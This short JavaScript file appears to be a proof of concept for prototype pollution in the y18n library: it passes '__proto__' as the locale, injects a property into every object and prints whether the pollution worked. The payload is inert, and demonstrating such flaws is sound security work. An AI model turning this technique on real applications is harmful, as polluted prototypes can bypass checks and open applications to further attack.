// vulnerable.js
const y18n = require('y18n')();

function exploit() {
  // attacker input
  const malicious = '__proto__';
  y18n.setLocale(malicious);
  y18n.updateLocale({ polluted: true });
}

exploit();

// Test whether the pollution took effect
if (({}).polluted) {
  console.log('Prototype polluted:', ({}).polluted);
} else {
  console.log('No pollution detected.');
}

